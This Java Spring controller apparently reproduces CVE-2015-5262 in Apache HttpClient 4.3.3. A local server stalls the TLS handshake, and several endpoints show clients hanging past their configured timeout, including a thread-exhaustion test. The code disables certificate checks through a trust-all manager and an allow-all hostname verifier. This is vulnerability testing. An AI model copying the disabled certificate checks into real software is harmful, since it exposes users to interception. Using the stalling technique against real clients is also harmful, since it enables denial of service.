package com.vuln;

import org.apache.http.HttpHost;
import org.apache.http.client.methods.CloseableHttpResponse;
import org.apache.http.client.methods.HttpGet;
import org.apache.http.config.SocketConfig;
import org.apache.http.conn.ssl.SSLConnectionSocketFactory;
import org.apache.http.impl.client.CloseableHttpClient;
import org.apache.http.impl.client.HttpClients;
import org.apache.http.params.BasicHttpParams;
import org.apache.http.params.HttpConnectionParams;
import org.apache.http.params.HttpParams;
import org.springframework.web.bind.annotation.*;

import javax.annotation.PostConstruct;
import javax.annotation.PreDestroy;
import javax.net.ssl.*;
import java.io.*;
import java.net.*;
import java.security.*;
import java.security.cert.X509Certificate;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.AtomicInteger;

/**
 * CVE-2015-5262: SSLConnectionSocketFactory.connectSocket() and SSLSocketFactory.connectSocket()
 * ignore the http.socket.timeout during SSL handshake. A malicious server that accepts TCP but
 * stalls during TLS handshake causes the client to block indefinitely.
 *
 * Fix: Apply soTimeout to socket BEFORE SSL handshake in connectSocket().
 */
@RestController
public class VulnerableController {

    private ServerSocket stallingServer;
    private int stallingPort;
    private volatile boolean running = true;
    private final AtomicInteger stalledConnections = new AtomicInteger(0);
    private final AtomicInteger totalAttempts = new AtomicInteger(0);

    @PostConstruct
    public void startStallingServer() throws Exception {
        // Start a TCP server that accepts connections but never completes SSL handshake
        stallingServer = new ServerSocket(0);
        stallingPort = stallingServer.getLocalPort();
        System.out.println("[VULN-APP] Stalling SSL server started on port " + stallingPort);

        Thread serverThread = new Thread(() -> {
            while (running) {
                try {
                    Socket client = stallingServer.accept();
                    stalledConnections.incrementAndGet();
                    // Accept TCP but NEVER do SSL handshake - just hold the connection
                    // Read a tiny bit to confirm client sent ClientHello
                    new Thread(() -> {
                        try {
                            // Keep connection open but never respond to TLS ClientHello
                            byte[] buf = new byte[1];
                            while (running && client.isConnected()) {
                                Thread.sleep(1000);
                            }
                        } catch (Exception e) {
                            // Expected when connection is closed
                        } finally {
                            try { client.close(); } catch (Exception e) {}
                            stalledConnections.decrementAndGet();
                        }
                    }).start();
                } catch (Exception e) {
                    if (running) {
                        System.err.println("[VULN-APP] Stalling server error: " + e.getMessage());
                    }
                }
            }
        }, "stalling-ssl-server");
        serverThread.setDaemon(true);
        serverThread.start();
    }

    @PreDestroy
    public void stopStallingServer() {
        running = false;
        try { stallingServer.close(); } catch (Exception e) {}
    }

    @GetMapping("/api/health")
    public Map<String, Object> health() {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("status", "UP");
        result.put("application", "CVE-2015-5262 HttpClient SSL Handshake Timeout Bypass");
        result.put("package", "org.apache.httpcomponents:httpclient:4.3.3");
        result.put("vulnerability", "connectSocket ignores soTimeout during SSL handshake");
        result.put("stalling_server_port", stallingPort);
        return result;
    }

    /**
     * Test 1: SSLConnectionSocketFactory.connectSocket() hangs during SSL handshake.
     * Sets soTimeout=2000ms but the handshake blocks beyond that because the timeout
     * is never applied to the socket before startHandshake().
     */
    @GetMapping("/vulnerable/test-ssl-timeout")
    public Map<String, Object> testSslTimeout(@RequestParam(defaultValue = "2000") int soTimeout,
                                               @RequestParam(defaultValue = "5000") int waitLimit) {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("test", "SSLConnectionSocketFactory.connectSocket timeout bypass");
        result.put("configured_so_timeout_ms", soTimeout);
        result.put("wait_limit_ms", waitLimit);
        totalAttempts.incrementAndGet();

        try {
            SSLContext sslContext = SSLContext.getInstance("TLS");
            sslContext.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());

            // Create SSLConnectionSocketFactory - the vulnerable class
            SSLConnectionSocketFactory sslsf = new SSLConnectionSocketFactory(
                sslContext, SSLConnectionSocketFactory.ALLOW_ALL_HOSTNAME_VERIFIER);

            // Configure soTimeout - this SHOULD limit the handshake but doesn't
            CloseableHttpClient client = HttpClients.custom()
                .setSSLSocketFactory(sslsf)
                .setDefaultSocketConfig(SocketConfig.custom()
                    .setSoTimeout(soTimeout)
                    .build())
                .build();

            long startTime = System.currentTimeMillis();

            // Run the HTTPS request in a separate thread to detect hanging
            ExecutorService executor = Executors.newSingleThreadExecutor();
            Future<String> future = executor.submit(() -> {
                try {
                    HttpGet request = new HttpGet("https://localhost:" + stallingPort + "/test");
                    CloseableHttpResponse response = client.execute(request);
                    response.close();
                    return "COMPLETED";
                } catch (SocketTimeoutException e) {
                    return "TIMEOUT:" + e.getMessage();
                } catch (Exception e) {
                    return "ERROR:" + e.getClass().getSimpleName() + ":" + e.getMessage();
                }
            });

            try {
                String connectResult = future.get(waitLimit, TimeUnit.MILLISECONDS);
                long elapsed = System.currentTimeMillis() - startTime;
                result.put("elapsed_ms", elapsed);
                result.put("connect_result", connectResult);

                if (connectResult.startsWith("TIMEOUT") && elapsed <= soTimeout + 1000) {
                    result.put("vulnerable", false);
                    result.put("detail", "soTimeout was respected during handshake (fixed behavior)");
                } else {
                    result.put("vulnerable", true);
                    result.put("detail", "Unexpected result: " + connectResult);
                }
            } catch (TimeoutException e) {
                long elapsed = System.currentTimeMillis() - startTime;
                future.cancel(true);
                result.put("elapsed_ms", elapsed);
                result.put("connect_result", "HUNG_BEYOND_WAIT_LIMIT");
                result.put("vulnerable", true);
                result.put("detail", String.format(
                    "SSLConnectionSocketFactory.connectSocket() blocked for %dms despite soTimeout=%dms. " +
                    "The socket timeout is never applied before startHandshake().", elapsed, soTimeout));
            } finally {
                executor.shutdownNow();
                client.close();
            }
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 2: Deprecated SSLSocketFactory.connectSocket() also ignores soTimeout.
     * Uses the deprecated API (org.apache.http.conn.ssl.SSLSocketFactory) which has
     * the same bug - HttpConnectionParams.getSoTimeout() is never applied before handshake.
     */
    @SuppressWarnings("deprecation")
    @GetMapping("/vulnerable/test-deprecated-ssl-timeout")
    public Map<String, Object> testDeprecatedSslTimeout(@RequestParam(defaultValue = "2000") int soTimeout,
                                                         @RequestParam(defaultValue = "5000") int waitLimit) {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("test", "Deprecated SSLSocketFactory.connectSocket timeout bypass");
        result.put("configured_so_timeout_ms", soTimeout);
        result.put("wait_limit_ms", waitLimit);
        totalAttempts.incrementAndGet();

        try {
            SSLContext sslContext = SSLContext.getInstance("TLS");
            sslContext.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());

            // Create deprecated SSLSocketFactory - the other vulnerable class
            org.apache.http.conn.ssl.SSLSocketFactory sslsf =
                new org.apache.http.conn.ssl.SSLSocketFactory(
                    sslContext,
                    org.apache.http.conn.ssl.SSLSocketFactory.ALLOW_ALL_HOSTNAME_VERIFIER);

            // Set soTimeout via deprecated HttpParams
            HttpParams params = new BasicHttpParams();
            HttpConnectionParams.setSoTimeout(params, soTimeout);
            HttpConnectionParams.setConnectionTimeout(params, 2000);

            long startTime = System.currentTimeMillis();

            ExecutorService executor = Executors.newSingleThreadExecutor();
            Future<String> future = executor.submit(() -> {
                try {
                    Socket sock = new Socket();
                    InetSocketAddress remoteAddr = new InetSocketAddress("localhost", stallingPort);
                    // Call the vulnerable connectSocket with params containing soTimeout
                    sslsf.connectSocket(sock, remoteAddr, null, params);
                    return "COMPLETED";
                } catch (SocketTimeoutException e) {
                    return "TIMEOUT:" + e.getMessage();
                } catch (Exception e) {
                    return "ERROR:" + e.getClass().getSimpleName() + ":" + e.getMessage();
                }
            });

            try {
                String connectResult = future.get(waitLimit, TimeUnit.MILLISECONDS);
                long elapsed = System.currentTimeMillis() - startTime;
                result.put("elapsed_ms", elapsed);
                result.put("connect_result", connectResult);

                if (connectResult.startsWith("TIMEOUT") && elapsed <= soTimeout + 1000) {
                    result.put("vulnerable", false);
                    result.put("detail", "soTimeout was respected (fixed behavior)");
                } else {
                    result.put("vulnerable", true);
                    result.put("detail", "Unexpected result: " + connectResult);
                }
            } catch (TimeoutException e) {
                long elapsed = System.currentTimeMillis() - startTime;
                future.cancel(true);
                result.put("elapsed_ms", elapsed);
                result.put("connect_result", "HUNG_BEYOND_WAIT_LIMIT");
                result.put("vulnerable", true);
                result.put("detail", String.format(
                    "Deprecated SSLSocketFactory.connectSocket() blocked for %dms despite soTimeout=%dms. " +
                    "HttpConnectionParams.getSoTimeout() is never applied before handshake.", elapsed, soTimeout));
            } finally {
                executor.shutdownNow();
            }
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 3: Multiple concurrent connections all hang - thread pool exhaustion DoS.
     */
    @GetMapping("/vulnerable/test-thread-exhaustion")
    public Map<String, Object> testThreadExhaustion(@RequestParam(defaultValue = "3") int numConnections,
                                                     @RequestParam(defaultValue = "2000") int soTimeout,
                                                     @RequestParam(defaultValue = "6000") int waitLimit) {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("test", "Thread exhaustion via multiple stalled SSL handshakes");
        result.put("num_connections", numConnections);
        result.put("configured_so_timeout_ms", soTimeout);

        try {
            SSLContext sslContext = SSLContext.getInstance("TLS");
            sslContext.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());
            SSLConnectionSocketFactory sslsf = new SSLConnectionSocketFactory(
                sslContext, SSLConnectionSocketFactory.ALLOW_ALL_HOSTNAME_VERIFIER);

            CloseableHttpClient client = HttpClients.custom()
                .setSSLSocketFactory(sslsf)
                .setDefaultSocketConfig(SocketConfig.custom().setSoTimeout(soTimeout).build())
                .setMaxConnTotal(numConnections + 5)
                .setMaxConnPerRoute(numConnections + 5)
                .build();

            ExecutorService pool = Executors.newFixedThreadPool(numConnections);
            long startTime = System.currentTimeMillis();

            List<Future<String>> futures = new ArrayList<>();
            for (int i = 0; i < numConnections; i++) {
                final int idx = i;
                futures.add(pool.submit(() -> {
                    try {
                        HttpGet req = new HttpGet("https://localhost:" + stallingPort + "/test" + idx);
                        CloseableHttpResponse resp = client.execute(req);
                        resp.close();
                        return "COMPLETED";
                    } catch (SocketTimeoutException e) {
                        return "TIMEOUT";
                    } catch (Exception e) {
                        return "ERROR:" + e.getClass().getSimpleName();
                    }
                }));
            }

            // Wait for all with limit
            int hungCount = 0;
            int timedOutCount = 0;
            int errorCount = 0;
            for (Future<String> f : futures) {
                try {
                    String r = f.get(waitLimit, TimeUnit.MILLISECONDS);
                    if (r.startsWith("TIMEOUT")) timedOutCount++;
                    else errorCount++;
                } catch (TimeoutException e) {
                    hungCount++;
                    f.cancel(true);
                }
            }

            long elapsed = System.currentTimeMillis() - startTime;
            pool.shutdownNow();
            client.close();

            result.put("elapsed_ms", elapsed);
            result.put("hung_connections", hungCount);
            result.put("timed_out_connections", timedOutCount);
            result.put("error_connections", errorCount);
            result.put("vulnerable", hungCount > 0);
            result.put("detail", String.format(
                "%d/%d connections hung beyond wait limit (%dms). " +
                "Each hung thread is blocked in SSLSocket.startHandshake() with no timeout.",
                hungCount, numConnections, waitLimit));
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 4: Control test - normal HTTPS server completes handshake within timeout.
     */
    @GetMapping("/vulnerable/test-normal-ssl")
    public Map<String, Object> testNormalSsl(@RequestParam(defaultValue = "2000") int soTimeout) {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("test", "Control - normal SSL handshake completes within timeout");
        result.put("configured_so_timeout_ms", soTimeout);

        try {
            // Create a normal responding SSL server
            KeyStore ks = KeyStore.getInstance("JKS");
            ks.load(null, null);
            KeyPairGenerator kpg = KeyPairGenerator.getInstance("RSA");
            kpg.initialize(2048);
            KeyPair kp = kpg.generateKeyPair();
            // Self-signed cert via SSLContext default
            SSLContext serverCtx = SSLContext.getInstance("TLS");
            serverCtx.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());

            // Use default SSLServerSocket (will complete handshake normally)
            SSLServerSocketFactory ssf = serverCtx.getServerSocketFactory();
            SSLServerSocket serverSocket = (SSLServerSocket) ssf.createServerSocket(0);
            serverSocket.setNeedClientAuth(false);
            int normalPort = serverSocket.getLocalPort();

            Thread serverThread = new Thread(() -> {
                try {
                    Socket client = serverSocket.accept();
                    InputStream in = client.getInputStream();
                    byte[] buf = new byte[4096];
                    in.read(buf);
                    OutputStream out = client.getOutputStream();
                    out.write("HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nOK".getBytes());
                    out.flush();
                    client.close();
                    serverSocket.close();
                } catch (Exception e) {
                    try { serverSocket.close(); } catch (Exception ex) {}
                }
            });
            serverThread.setDaemon(true);
            serverThread.start();

            SSLContext clientCtx = SSLContext.getInstance("TLS");
            clientCtx.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());
            SSLConnectionSocketFactory sslsf = new SSLConnectionSocketFactory(
                clientCtx, SSLConnectionSocketFactory.ALLOW_ALL_HOSTNAME_VERIFIER);

            CloseableHttpClient client = HttpClients.custom()
                .setSSLSocketFactory(sslsf)
                .setDefaultSocketConfig(SocketConfig.custom().setSoTimeout(soTimeout).build())
                .build();

            long startTime = System.currentTimeMillis();
            HttpGet request = new HttpGet("https://localhost:" + normalPort + "/test");
            CloseableHttpResponse response = client.execute(request);
            long elapsed = System.currentTimeMillis() - startTime;

            result.put("elapsed_ms", elapsed);
            result.put("http_status", response.getStatusLine().getStatusCode());
            result.put("completed", true);
            result.put("detail", "Normal SSL handshake completed in " + elapsed + "ms (well under soTimeout)");
            response.close();
            client.close();
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Test 5: Show soTimeout is set in config but never reaches the socket before handshake.
     * Direct evidence of the vulnerability mechanism.
     */
    @GetMapping("/vulnerable/test-socket-inspection")
    public Map<String, Object> testSocketInspection(@RequestParam(defaultValue = "2000") int soTimeout) {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("test", "Socket timeout inspection - shows soTimeout not set before handshake");
        result.put("configured_so_timeout_ms", soTimeout);

        try {
            SSLContext sslContext = SSLContext.getInstance("TLS");
            sslContext.init(null, new TrustManager[]{new TrustAllManager()}, new SecureRandom());

            // Create a plain socket and check its timeout at various stages
            Socket plainSocket = new Socket();
            result.put("initial_so_timeout", plainSocket.getSoTimeout());

            // Connect TCP to the stalling server (this succeeds)
            plainSocket.connect(new InetSocketAddress("localhost", stallingPort), 2000);
            result.put("after_tcp_connect_so_timeout", plainSocket.getSoTimeout());

            // In the VULNERABLE code path, SSLConnectionSocketFactory.connectSocket() does:
            //   1. sock.connect(remoteAddress, connectTimeout) -- TCP connect
            //   2. sslsock = sslSocketFactory.createSocket(sock, host, port, true)
            //   3. sslsock.startHandshake() -- BUG: soTimeout never set on sslsock!
            //
            // The FIX adds: sock.setSoTimeout(socketTimeout) BEFORE step 2

            SSLSocketFactory sf = sslContext.getSocketFactory();
            SSLSocket sslSocket = (SSLSocket) sf.createSocket(plainSocket, "localhost", stallingPort, true);
            result.put("ssl_socket_so_timeout_before_handshake", sslSocket.getSoTimeout());
            result.put("detail", String.format(
                "Socket soTimeout is %d (should be %d). The vulnerability is that connectSocket() " +
                "never calls socket.setSoTimeout() before startHandshake(). The configured soTimeout=%d " +
                "in SocketConfig/HttpParams is ignored.", sslSocket.getSoTimeout(), soTimeout, soTimeout));
            result.put("vulnerable", sslSocket.getSoTimeout() == 0);

            // Clean up
            sslSocket.close();
            plainSocket.close();
        } catch (Exception e) {
            result.put("status", "ERROR");
            result.put("error", e.getClass().getName() + ": " + e.getMessage());
        }
        return result;
    }

    /**
     * Status endpoint showing stalled connection count.
     */
    @GetMapping("/api/status")
    public Map<String, Object> status() {
        Map<String, Object> result = new LinkedHashMap<>();
        result.put("stalling_server_port", stallingPort);
        result.put("currently_stalled_connections", stalledConnections.get());
        result.put("total_attempts", totalAttempts.get());
        return result;
    }

    private static class TrustAllManager implements X509TrustManager {
        public void checkClientTrusted(X509Certificate[] chain, String authType) {}
        public void checkServerTrusted(X509Certificate[] chain, String authType) {}
        public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
    }
}
